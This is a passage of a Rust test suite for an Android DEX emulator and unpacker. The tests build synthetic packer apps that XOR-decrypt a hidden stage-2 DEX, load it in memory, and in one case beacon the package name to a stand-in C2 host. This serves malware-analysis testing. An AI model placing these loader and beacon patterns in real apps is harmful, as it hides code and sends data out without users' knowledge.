        r#"https://c2.test/cmd={"ok":true}"#,
        "--no-jdk-helper",
        "--json",
    ]);
    assert_eq!(run.code, 0, "stderr: {}", run.stderr);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "stdout: {}",
        run.stdout
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    assert_eq!(
        val,
        dexrs_plugin::WireValue::string(r#"bot-v1|com.test.bot|cmd-token|200|{"ok":true}"#),
        "Java code must receive constructed Bot instance, live Context, and mocked HTTP body"
    );

    let events = parsed
        .get("captured_events")
        .expect("expected captured_events in --json output")
        .items();
    let has_kind = |k: &str| {
        events.iter().any(|ev| {
            ev.get("kind")
                .and_then(dexrs_plugin::json::JsonValue::as_string)
                .as_deref()
                == Some(k)
        })
    };
    assert!(
        has_kind("http_request"),
        "missing http_request: {}",
        run.stdout
    );
    assert!(has_kind("dns_lookup"), "missing dns_lookup: {}", run.stdout);
    assert!(
        has_kind("process_exec"),
        "missing process_exec: {}",
        run.stdout
    );
    assert!(
        has_kind("call_capture"),
        "missing call_capture: {}",
        run.stdout
    );

    // Also verify dotted `new:pkg.Bot`, `ctx:` synonym, and human output `captured_events:`.
    let human = dexrs([
        "eval",
        apk_path.to_str().unwrap(),
        "--method",
        "Lpkg/Bot;->beacon(Landroid/content/Context;)Ljava/lang/String;",
        "--arg",
        "new:pkg.Bot",
        "--arg",
        "ctx:",
        "--capture-call",
        "Base64.decode",
        "--mock-http",
        r#"https://c2.test/cmd={"ok":true}"#,
        "--no-jdk-helper",
    ]);
    assert_eq!(human.code, 0, "stderr: {}", human.stderr);
    assert!(
        human.stdout.contains("captured_events:"),
        "human output must render captured_events:\n{}",
        human.stdout
    );
    assert!(human.stdout.contains("http_request"), "{}", human.stdout);
    assert!(human.stdout.contains("dns_lookup"), "{}", human.stdout);
    assert!(human.stdout.contains("process_exec"), "{}", human.stdout);
    assert!(human.stdout.contains("call_capture"), "{}", human.stdout);
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_cli_unpack_subcommand_extracts_stage2_dex_and_c2_events() {
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for dexrs unpack E2E test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-w15-unpack-subcmd");

    // 1. Build a real stage-2 DEX payload and XOR-encrypt it with 0x5A into `assets/stage2.enc`.
    let stage2_dex = build_single_int_return_dex(0x1337_cafe);
    let stage2_enc: Vec<u8> = stage2_dex.iter().map(|&b| b ^ 0x5A).collect();

    // 2. Compile `pkg.PackerApp extends android.app.Application` whose `attachBaseContext(Context)`
    // decrypts `assets/stage2.enc`, loads it via `InMemoryDexClassLoader`, and sends a C2 beacon.
    let Some(stage1_dex_path) = compile_java_to_dex(
        &scratch,
        "packer-dex",
        "PackerApp.java",
        r#"
package pkg;

import android.app.Application;
import android.content.Context;
import dalvik.system.InMemoryDexClassLoader;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.ByteBuffer;

public class PackerApp extends Application {
    @Override
    protected void attachBaseContext(Context base) {
        super.attachBaseContext(base);
        try {
            InputStream in = base.getAssets().open("stage2.enc");
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buf = new byte[512];
            int n;
            while ((n = in.read(buf)) > 0) {
                baos.write(buf, 0, n);
            }
            in.close();
            byte[] enc = baos.toByteArray();
            byte[] plain = new byte[enc.length];
            for (int i = 0; i < enc.length; i++) {
                plain[i] = (byte) (enc[i] ^ 0x5A);
            }
            new InMemoryDexClassLoader(ByteBuffer.wrap(plain), PackerApp.class.getClassLoader());

            HttpURLConnection conn = (HttpURLConnection) new URL("https://beacon.c2.test/hello").openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            OutputStream os = conn.getOutputStream();
            os.write(("pkg=" + base.getPackageName()).getBytes("UTF-8"));
            os.close();
            conn.getResponseCode();
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let stage1_dex = std::fs::read(&stage1_dex_path).unwrap();
    let axml = build_synthetic_app_axml("com.test.packer", "pkg.PackerApp", 26);
    let apk_path = scratch.join("packed.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &stage1_dex),
            (b"AndroidManifest.xml", &axml),
            (b"assets/stage2.enc", &stage2_enc),
        ]),
    )
    .unwrap();

    // 3. Run one-command `dexrs unpack <apk> -o <out_dir>`!
    let out_dir = scratch.join("unpacked_out");
    let run = dexrs([
        "unpack",
        apk_path.to_str().unwrap(),
        "-o",
        out_dir.to_str().unwrap(),
        "--no-jdk-helper",
    ]);
    assert_eq!(
        run.code, 0,
        "stderr: {}\nstdout: {}",
        run.stderr, run.stdout
    );
    assert!(
        run.stdout.contains("Lpkg/PackerApp;"),
        "summary should mention discovered Application class:\n{}",
        run.stdout
    );
    assert!(
        run.stdout.contains("captured_events:"),
        "summary should print C2 captured_events:\n{}",
        run.stdout
    );
    assert!(
        run.stdout.contains("https://beacon.c2.test/hello"),
        "summary should mention beacon URL:\n{}",
        run.stdout
    );

    // 4. Assert `00_dynamic_dex_in-memory-dex-0.dex` dumped byte-for-byte.
    let dumped_dex_path = out_dir.join("00_dynamic_dex_in-memory-dex-0.dex");
    assert!(
        dumped_dex_path.is_file(),
        "expected dumped stage-2 DEX at `{}`",
        dumped_dex_path.display()
    );
    let dumped_dex = std::fs::read(&dumped_dex_path).unwrap();
    assert_eq!(
        dumped_dex, stage2_dex,
        "dumped stage-2 DEX must match original payload byte-for-byte"
    );

    // 5. Assert `<out_dir>/unpack-report.json` has valid DEX stats & C2 `captured_events`.
    let report_path = out_dir.join("unpack-report.json");
    assert!(report_path.is_file(), "expected unpack-report.json");
    let report_text = std::fs::read_to_string(&report_path).unwrap();
    let report = dexrs_plugin::json::JsonValue::parse_compact(&report_text).unwrap();
    assert_eq!(
        report
            .get("application_class")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("Lpkg/PackerApp;")
    );
    assert_eq!(
        report
            .get("package_name")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("com.test.packer")
    );
    assert_eq!(
        report
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("void")
    );

    assert_eq!(
        report
            .get("recovered_dex_count")
            .and_then(dexrs_plugin::json::JsonValue::as_u64),
        Some(1),
        "{report_text}"
    );
    let dexes = report
        .get("recovered_dexes")
        .expect("expected recovered_dexes")
        .items();
    assert_eq!(dexes.len(), 1, "{report_text}");
    assert_eq!(
        dexes[0]
            .get("hollowed_method_count")
            .and_then(dexrs_plugin::json::JsonValue::as_u64),
        Some(0),
        "{report_text}"
    );
    assert_eq!(
        dexes[0]
            .get("class_count")
            .and_then(dexrs_plugin::json::JsonValue::as_u64),
        Some(1)
    );
    assert!(
        dexes[0]
            .get("method_count")
            .and_then(dexrs_plugin::json::JsonValue::as_u64)
            .is_some_and(|n| n >= 1)
    );
    assert_eq!(
        dexes[0]
            .get("sha256")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .map(|s| s.len()),
        Some(64)
    );

    let events = report
        .get("captured_events")
        .expect("expected captured_events in unpack-report.json")
        .items();
    assert!(
        events.iter().any(|ev| {
            ev.get("kind")
                .and_then(dexrs_plugin::json::JsonValue::as_string)
                .as_deref()
                == Some("http_request")
                && ev
                    .get("target")
                    .and_then(dexrs_plugin::json::JsonValue::as_string)
                    .as_deref()
                    == Some("https://beacon.c2.test/hello")
        }),
        "expected http_request beacon event in unpack-report.json:\n{report_text}"
    );
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_cli_unpack_run_on_create_reuses_application_instance_fields() {
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for dexrs unpack --run-on-create E2E test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-w15-unpack-oncreate");
    let stage2_dex = build_single_int_return_dex(0x55aa_1234);
    let stage2_enc: Vec<u8> = stage2_dex.iter().map(|&b| b ^ 0x3C).collect();

    // `attachBaseContext` initializes instance field `xorKey` and saves `base`;
    // `onCreate` must run on the EXACT SAME `Application` instance so `this.xorKey` and
    // `this.savedCtx` are preserved and stage-2 decryption succeeds.
    let Some(stage1_dex_path) = compile_java_to_dex(
        &scratch,
        "packer-oncreate-dex",
        "TwoStageApp.java",
        r#"
package pkg;

import android.app.Application;
import android.content.Context;
import dalvik.system.InMemoryDexClassLoader;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.nio.ByteBuffer;

public class TwoStageApp extends Application {
    private int xorKey;
    private Context savedCtx;

    @Override
    protected void attachBaseContext(Context base) {
        super.attachBaseContext(base);
        this.xorKey = 0x3C;
        this.savedCtx = base;
    }

    @Override
    public void onCreate() {
        if (this.xorKey != 0x3C || this.savedCtx == null) {
            throw new IllegalStateException("onCreate ran on a fresh Application instance");
        }
        try {
            InputStream in = this.savedCtx.getAssets().open("stage2.enc");
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buf = new byte[512];
            int n;
            while ((n = in.read(buf)) > 0) {
                baos.write(buf, 0, n);
            }
            in.close();
            byte[] enc = baos.toByteArray();
            byte[] plain = new byte[enc.length];
            for (int i = 0; i < enc.length; i++) {
                plain[i] = (byte) (enc[i] ^ this.xorKey);
            }
            new InMemoryDexClassLoader(ByteBuffer.wrap(plain), TwoStageApp.class.getClassLoader());
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let stage1_dex = std::fs::read(&stage1_dex_path).unwrap();
    let axml = build_synthetic_app_axml("com.test.twostage", "pkg.TwoStageApp", 26);
    let apk_path = scratch.join("twostage.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &stage1_dex),
            (b"AndroidManifest.xml", &axml),
            (b"assets/stage2.enc", &stage2_enc),
        ]),
    )
    .unwrap();

    let out_dir = scratch.join("unpacked_oncreate");
    let run = dexrs([
        "unpack",
        apk_path.to_str().unwrap(),
        "-o",
        out_dir.to_str().unwrap(),
        "--run-on-create",
        "--no-jdk-helper",
    ]);
    assert_eq!(
        run.code, 0,
        "stderr: {}\nstdout: {}",
        run.stderr, run.stdout
    );

    let dumped_dex_path = out_dir.join("00_dynamic_dex_in-memory-dex-0.dex");
    assert!(
        dumped_dex_path.is_file(),
        "expected dumped stage-2 DEX from onCreate at `{}`",
        dumped_dex_path.display()
    );
    assert_eq!(std::fs::read(&dumped_dex_path).unwrap(), stage2_dex);

    let report_text = std::fs::read_to_string(out_dir.join("unpack-report.json")).unwrap();
    let report = dexrs_plugin::json::JsonValue::parse_compact(&report_text).unwrap();
    assert_eq!(
        report
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("void"),
        "{report_text}"
    );
    let entries = report.get("entry_methods").expect("entry_methods").items();
    assert_eq!(entries.len(), 2, "{report_text}");
    assert_eq!(
        report
            .get("recovered_dexes")
            .expect("recovered_dexes")
            .items()
            .len(),
        1,
        "{report_text}"
    );
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_cli_unpack_exits_nonzero_when_phase_fails_and_no_dex_recovered() {
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for dexrs unpack failure E2E test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-unpack-fail-nonzero");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "failing-app-dex",
        "FailingApp.java",
        r#"
package pkg;

import android.app.Application;
import android.content.Context;

public class FailingApp extends Application {
    @Override
    protected void attachBaseContext(Context base) {
        throw new IllegalStateException("attach failed");
    }

    @Override
    public void onCreate() {
        // Succeeds (void), but must NOT mask the failed attachBaseContext phase.
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let stage1_dex = std::fs::read(&dex_path).unwrap();
    let axml = build_synthetic_app_axml("com.test.failing", "pkg.FailingApp", 26);
    let apk_path = scratch.join("failing.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &stage1_dex),
            (b"AndroidManifest.xml", &axml),
        ]),
    )
    .unwrap();

    let out_dir = scratch.join("out");
    let run = dexrs([
        "unpack",
        apk_path.to_str().unwrap(),
        "-o",
        out_dir.to_str().unwrap(),
        "--run-on-create",
        "--no-jdk-helper",
    ]);
    assert_eq!(
        run.code, 1,
        "expected non-zero exit when nothing recovered; stderr: {}\nstdout: {}",
        run.stderr, run.stdout
    );

    let report_text = std::fs::read_to_string(out_dir.join("unpack-report.json")).unwrap();
    let report = dexrs_plugin::json::JsonValue::parse_compact(&report_text).unwrap();
    assert_eq!(
        report
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("threw"),
        "{report_text}"
    );
    assert_eq!(
        report
            .get("recovered_dex_count")
            .and_then(dexrs_plugin::json::JsonValue::as_u64),
        Some(0),
        "{report_text}"
    );
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_cli_unpack_entry_activity_recovers_dex_when_application_does_nothing() {
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for dexrs unpack --entry E2E test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-unpack-entry-activity");
    let stage2_dex = build_single_int_return_dex(0x1337_cafe);

    // Idle Application + launcher Activity that loads a stage-2 DEX from assets.
    let Some(stage1_dex_path) = compile_java_to_dex(
        &scratch,
        "entry-dex",
        "IdleApp.java",
        r#"
package pkg;

import android.app.Activity;
import android.app.Application;
import android.content.Context;
import android.os.Bundle;
import dalvik.system.InMemoryDexClassLoader;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.nio.ByteBuffer;

class LoaderActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        try {
            InputStream in = getAssets().open("stage2.dex");
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buf = new byte[512];
            int n;
            while ((n = in.read(buf)) > 0) {
                baos.write(buf, 0, n);
            }
            in.close();
            new InMemoryDexClassLoader(
                ByteBuffer.wrap(baos.toByteArray()), LoaderActivity.class.getClassLoader());
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }
}

public class IdleApp extends Application {
    @Override
    protected void attachBaseContext(Context base) {
        super.attachBaseContext(base);
    }

    @Override
    public void onCreate() {
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let stage1_dex = std::fs::read(&stage1_dex_path).unwrap();
    let axml = build_synthetic_app_activity_axml(
        "com.test.entry",
        "pkg.IdleApp",
        "pkg.LoaderActivity",
        26,
    );
    let apk_path = scratch.join("entry.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &stage1_dex),
            (b"AndroidManifest.xml", &axml),
            (b"assets/stage2.dex", &stage2_dex),
        ]),
    )
    .unwrap();

    // `--entry application`: the Application alone recovers nothing.
    let app_out = scratch.join("out_application");
    let app_run = dexrs([
        "unpack",
        apk_path.to_str().unwrap(),
        "-o",
        app_out.to_str().unwrap(),
        "--no-jdk-helper",
        "--entry",
        "application",
    ]);
    assert_eq!(
        app_run.code, 1,
        "expected no DEX without component entry; stderr: {}\nstdout: {}",
        app_run.stderr, app_run.stdout
    );

    // Default `--entry auto`: falls back to the launcher Activity and recovers the payload.
    let out_dir = scratch.join("out_auto");
    let run = dexrs([
        "unpack",
        apk_path.to_str().unwrap(),
        "-o",
        out_dir.to_str().unwrap(),
        "--no-jdk-helper",
    ]);
    assert_eq!(
        run.code, 0,
        "stderr: {}\nstdout: {}",
        run.stderr, run.stdout
    );
    let dumped = out_dir.join("00_dynamic_dex_in-memory-dex-0.dex");
    assert!(
        dumped.is_file(),
        "expected stage-2 payload at `{}`\n{}",
        dumped.display(),
        run.stdout
    );
    assert_eq!(std::fs::read(&dumped).unwrap(), stage2_dex);

    let report_text = std::fs::read_to_string(out_dir.join("unpack-report.json")).unwrap();
    let report = dexrs_plugin::json::JsonValue::parse_compact(&report_text).unwrap();
    assert_eq!(
        report
            .get("entry")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("auto"),
        "{report_text}"
    );
    assert_eq!(
        report
            .get("recovered_dex_count")
            .and_then(dexrs_plugin::json::JsonValue::as_u64),
        Some(1),
        "{report_text}"
    );
    let entry_methods = report.get("entry_methods").expect("entry_methods").items();
    assert!(
        entry_methods.iter().any(|m| m
            .as_string()
            .is_some_and(|s| s.contains("LoaderActivity;->onCreate"))),
        "expected LoaderActivity.onCreate among entry methods: {report_text}"
    );
}

#[cfg(all(feature = "vm", feature = "server"))]
fn build_multi_pkg_arsc() -> Vec<u8> {
    const RES_STRING_POOL_TYPE: u16 = 0x0001;
    const RES_TABLE_TYPE: u16 = 0x0002;
    const RES_TABLE_PACKAGE_TYPE: u16 = 0x0200;
    const RES_TABLE_TYPE_TYPE: u16 = 0x0201;
    const TYPE_STRING: u8 = 0x03;

    fn push_hdr(buf: &mut Vec<u8>, ty: u16, hdr: u16, size: u32) {
        buf.extend_from_slice(&ty.to_le_bytes());
        buf.extend_from_slice(&hdr.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
    }

    fn utf16_pool(items: &[&str]) -> Vec<u8> {
        let mut offsets = Vec::with_capacity(items.len());
        let mut data = Vec::new();
        for s in items {
            offsets.push(data.len() as u32);
            let units: Vec<u16> = s.encode_utf16().collect();
            data.extend_from_slice(&(units.len() as u16).to_le_bytes());
            for u in units {
                data.extend_from_slice(&u.to_le_bytes());
            }
            data.extend_from_slice(&0u16.to_le_bytes());
        }
        while data.len() % 4 != 0 {
            data.push(0);
        }
        let hdr: u16 = 28;
        let strings_start = u32::from(hdr) + (items.len() as u32) * 4;
        let total = strings_start + data.len() as u32;
        let mut out = Vec::with_capacity(total as usize);
        push_hdr(&mut out, RES_STRING_POOL_TYPE, hdr, total);
        out.extend_from_slice(&(items.len() as u32).to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&strings_start.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        for off in offsets {
            out.extend_from_slice(&off.to_le_bytes());
        }
        out.extend_from_slice(&data);
        out
    }

    fn build_type_chunk(type_id: u8, entries: &[(u32, u32)]) -> Vec<u8> {
        let mut config_bytes = vec![0u8; 48];
        config_bytes[0..4].copy_from_slice(&48u32.to_le_bytes());
        let type_hdr = (20 + config_bytes.len()) as u16;
        let entries_start = u32::from(type_hdr) + (entries.len() as u32) * 4;
        let type_total = entries_start + (entries.len() as u32) * 16;
        let mut chunk = Vec::with_capacity(type_total as usize);
        push_hdr(&mut chunk, RES_TABLE_TYPE_TYPE, type_hdr, type_total);
        chunk.push(type_id);
        chunk.push(0);
        chunk.extend_from_slice(&0u16.to_le_bytes());
        chunk.extend_from_slice(&(entries.len() as u32).to_le_bytes());
        chunk.extend_from_slice(&entries_start.to_le_bytes());
        chunk.extend_from_slice(&config_bytes);
        for i in 0..entries.len() {
            chunk.extend_from_slice(&((i as u32) * 16).to_le_bytes());
        }
        for &(key_idx, global_str_idx) in entries {
            chunk.extend_from_slice(&8u16.to_le_bytes());
            chunk.extend_from_slice(&0u16.to_le_bytes());
            chunk.extend_from_slice(&key_idx.to_le_bytes());
            chunk.extend_from_slice(&8u16.to_le_bytes());
            chunk.push(0);
            chunk.push(TYPE_STRING);
            chunk.extend_from_slice(&global_str_idx.to_le_bytes());
        }
        chunk
    }

    fn build_pkg_chunk(
        pkg_id: u32,
        pkg_name: &str,
        types: &[&str],
        keys: &[&str],
        chunks: &[Vec<u8>],
    ) -> Vec<u8> {
        let type_pool = utf16_pool(types);
        let key_pool = utf16_pool(keys);
        let pkg_hdr: u16 = 288;
        let type_strings_off = u32::from(pkg_hdr);
        let key_strings_off = type_strings_off + type_pool.len() as u32;
        let chunks_len: u32 = chunks.iter().map(|c| c.len() as u32).sum();
        let pkg_total = key_strings_off + key_pool.len() as u32 + chunks_len;
        let mut pkg = Vec::with_capacity(pkg_total as usize);
        push_hdr(&mut pkg, RES_TABLE_PACKAGE_TYPE, pkg_hdr, pkg_total);
        pkg.extend_from_slice(&pkg_id.to_le_bytes());
        let mut name_units = [0u16; 128];
        for (dst, u) in name_units.iter_mut().zip(pkg_name.encode_utf16()) {
            *dst = u;
        }
        for u in name_units {
            pkg.extend_from_slice(&u.to_le_bytes());
        }
        pkg.extend_from_slice(&type_strings_off.to_le_bytes());
        pkg.extend_from_slice(&(types.len() as u32).to_le_bytes());
        pkg.extend_from_slice(&key_strings_off.to_le_bytes());
        pkg.extend_from_slice(&(keys.len() as u32).to_le_bytes());
        pkg.extend_from_slice(&0u32.to_le_bytes());
        pkg.extend_from_slice(&type_pool);
        pkg.extend_from_slice(&key_pool);
        for c in chunks {
            pkg.extend_from_slice(c);
        }
        pkg
    }

    let global_pool = utf16_pool(&["DemoApp", "res/raw/payload.bin", "LibApp"]);
    let pkg1 = build_pkg_chunk(
        0x7f,
        "com.example.resapp",
        &["string", "raw"],
        &["app_name", "payload"],
        &[
            build_type_chunk(1, &[(0, 0)]),
            build_type_chunk(2, &[(1, 1)]),
        ],
    );
    let pkg2 = build_pkg_chunk(
        0x80,
        "com.example.reslib",
        &["string"],
        &["app_name"],
        &[build_type_chunk(1, &[(0, 2)])],
    );

    let table_total = (12 + global_pool.len() + pkg1.len() + pkg2.len()) as u32;
    let mut table = Vec::with_capacity(table_total as usize);
    push_hdr(&mut table, RES_TABLE_TYPE, 12, table_total);
    table.extend_from_slice(&2u32.to_le_bytes());
    table.extend_from_slice(&global_pool);
    table.extend_from_slice(&pkg1);
    table.extend_from_slice(&pkg2);
    table
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn artifact_apk_context_resource_id_resolves_all_get_identifier_forms() {
    use dexrs::commands::eval::ArtifactApkContext;
    use dexrs_container::Artifact;
    use dexrs_plugin::EvalApkContext as _;

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-w16-artifact-resource-id");
    let dex_bytes = std::fs::read(fixtures_dir().join("java-arith.dex")).unwrap();
    let axml = build_synthetic_pkg_axml("com.example.resapp", 26);
    let arsc = build_multi_pkg_arsc();

    let apk_path = scratch.join("resid.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &dex_bytes),
            (b"AndroidManifest.xml", &axml),
            (b"resources.arsc", &arsc),
        ]),
    )
    .unwrap();

    let artifact = Artifact::open(&apk_path).unwrap();
    let ctx = ArtifactApkContext::new(&artifact);

    assert_eq!(
        ctx.resource_id("app_name", "string", "com.example.resapp"),
        Some(0x7f01_0000)
    );
    assert_eq!(
        ctx.resource_id("app_name", "string", "com.example.reslib"),
        Some(0x8001_0000)
    );
    assert_eq!(ctx.resource_id("app_name", "string", ""), Some(0x7f01_0000));
    assert_eq!(
        ctx.resource_id("app_name", "string", "com.repackaged.other"),
        None
    );
    assert_eq!(ctx.resource_id("raw/payload", "", ""), Some(0x7f02_0000));
    assert_eq!(
        ctx.resource_id("raw/payload", "string", "com.example.resapp"),
        Some(0x7f02_0000)
    );
    assert_eq!(
        ctx.resource_id("com.example.resapp:string/app_name", "", ""),
        Some(0x7f01_0000)
    );
    assert_eq!(
        ctx.resource_id(
            "com.example.reslib:string/app_name",
            "raw",
            "com.example.resapp"
        ),
        Some(0x8001_0000)
    );
    assert_eq!(
        ctx.resource_id(
            "com.example.reslib:app_name",
            "string",
            "com.example.resapp"
        ),
        Some(0x8001_0000)
    );
    assert_eq!(ctx.resource_id("com.other:string/app_name", "", ""), None);
    assert_eq!(
        ctx.resource_id("com.other:string/app_name", "", "com.example.resapp"),
        None
    );
    assert_eq!(
        ctx.resource_id("com.other:app_name", "string", "com.example.resapp"),
        None
    );

    // Single-package APK falls back for repackaged `def_pkg`, while explicit inline `pkg:` stays strict.
    let single_arsc = build_single_string_arsc("com.example.orig", "app_name", "OrigApp");
    let single_path = scratch.join("single-pkg-resid.apk");
    std::fs::write(
        &single_path,
        stored_zip(&[
            (b"classes.dex", &dex_bytes),
            (b"AndroidManifest.xml", &axml),
            (b"resources.arsc", &single_arsc),
        ]),
    )
    .unwrap();
    let single_artifact = Artifact::open(&single_path).unwrap();
    let single_ctx = ArtifactApkContext::new(&single_artifact);
    assert_eq!(
        single_ctx.resource_id("app_name", "string", "com.repackaged.other"),
        Some(0x7f01_0000)
    );
    assert_eq!(
        single_ctx.resource_id("com.other:string/app_name", "", ""),
        None
    );

    assert_eq!(
        ctx.resource_id("does_not_exist", "string", "com.example.resapp"),
        None
    );
    assert_eq!(
        ctx.resource_id("app_name", "raw", "com.example.resapp"),
        None
    );
    assert_eq!(ctx.resource_id("", "string", "com.example.resapp"), None);
    assert_eq!(ctx.resource_id("app_name", "", "com.example.resapp"), None);
    assert_eq!(ctx.resource_id(":string/app_name", "", ""), None);
    assert_eq!(ctx.resource_id("com.example.resapp:string/", "", ""), None);
    assert_eq!(
        ctx.resource_id("com.example.resapp:/app_name", "", ""),
        None
    );

    // APK without `resources.arsc` returns `None`.
    let no_arsc_path = scratch.join("no-arsc.apk");
    std::fs::write(&no_arsc_path, stored_zip(&[(b"classes.dex", &dex_bytes)])).unwrap();
    let no_arsc_artifact = Artifact::open(&no_arsc_path).unwrap();
    let no_arsc_ctx = ArtifactApkContext::new(&no_arsc_artifact);
    assert_eq!(
        no_arsc_ctx.resource_id("app_name", "string", "com.example.resapp"),
        None
    );
}

#[cfg(feature = "vm")]
#[test]
fn eval_cli_accepts_unpacked_apk_directory() {
    let dir = std::env::temp_dir().join(format!("dexrs-eval-dir-test-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("assets")).unwrap();
    let fixture = dexrs_testkit::fixtures_dir().join("java-naming.dex");
    let dex_bytes = std::fs::read(&fixture).unwrap();
    std::fs::write(dir.join("classes.dex"), &dex_bytes).unwrap();
    std::fs::write(dir.join("assets/hello.txt"), b"from-unpacked-dir").unwrap();

    // Pick any 0-arg or simple method via `dexrs eval <dir>` — even evaluating an overlay or
    // checking that directory opening succeeds and enters the VM (not "not a regular file").
    let run = dexrs([
        "eval",
        dir.to_str().unwrap(),
        "--method",
        "Lfx/java/naming/Naming;->nonExistent()V",
        "--no-jdk-helper",
    ]);
    let _ = std::fs::remove_dir_all(&dir);
    assert!(
        !run.stderr.contains("not a regular file") && !run.stderr.contains("Is a directory"),
        "expected unpacked dir to open cleanly (only method-not-found), got stderr: {}",
        run.stderr
    );
    assert!(
        run.stderr.contains("method")
            || run.stderr.contains("not found")
            || run.stderr.contains("Naming"),
        "expected method lookup error after opening unpacked dir, got stderr: {}",
        run.stderr
    );
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_reloads_captured_stage2_dex_and_runs_its_code() {
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available");
        return;
    }
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-stage2-reload");
    let Some(stage2_dex_path) = compile_java_to_dex(
        &scratch,
        "stage2",
        "Hidden.java",
        r#"
package hidden;

public class Hidden {
    public static String secret(String seed) {
        return new StringBuilder(seed).reverse().toString() + "-" + Hidden.class.getClassLoader().getClass().getName();
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let stage2 = std::fs::read(&stage2_dex_path).unwrap();
    let enc: Vec<u8> = stage2.iter().map(|&b| b ^ 0x5A).collect();

    let Some(stage1_dex_path) = compile_java_to_dex(
        &scratch,
        "stage1",
        "Loader.java",
        r#"
package pkg;

import android.content.Context;
import dalvik.system.InMemoryDexClassLoader;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.nio.ByteBuffer;

public class Loader {
    public static String run(Context ctx) throws Exception {
        InputStream in = ctx.getAssets().open("p.bin");
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[256];
        int n;
        while ((n = in.read(buf)) > 0) {
            out.write(buf, 0, n);
        }
        byte[] b = out.toByteArray();
        for (int i = 0; i < b.length; i++) {
            b[i] ^= 0x5A;
        }
        ByteBuffer direct = ByteBuffer.allocateDirect(b.length);
        direct.put(b);
        direct.position(0);
        ClassLoader cl = new InMemoryDexClassLoader(direct, Loader.class.getClassLoader());
        boolean hiddenFromApp;
        try {
            Class.forName("hidden.Hidden");
            hiddenFromApp = false;
        } catch (ClassNotFoundException e) {
            hiddenFromApp = true;
        }
        Class<?> c = cl.loadClass("hidden/Hidden");
        String s = (String) c.getMethod("secret", String.class).invoke(null, "abc");
        return s + ":" + hiddenFromApp;
    }

    // What packers do: the payload's elements join those of the app's own loader.
    public static String merged(Context ctx) throws Exception {
        InputStream in = ctx.getAssets().open("p.bin");
        byte[] b = new byte[in.available()];
        for (int at = 0; at < b.length; at += in.read(b, at, b.length - at)) {}
        for (int i = 0; i < b.length; i++) b[i] ^= 0x5A;
        ClassLoader app = Loader.class.getClassLoader();
        Object ours = field(Class.forName("dalvik.system.BaseDexClassLoader"), "pathList").get(app);
        Object theirs = field(Class.forName("dalvik.system.BaseDexClassLoader"), "pathList")
            .get(new InMemoryDexClassLoader(ByteBuffer.wrap(b), app));
        java.lang.reflect.Field elements = field(ours.getClass(), "dexElements");
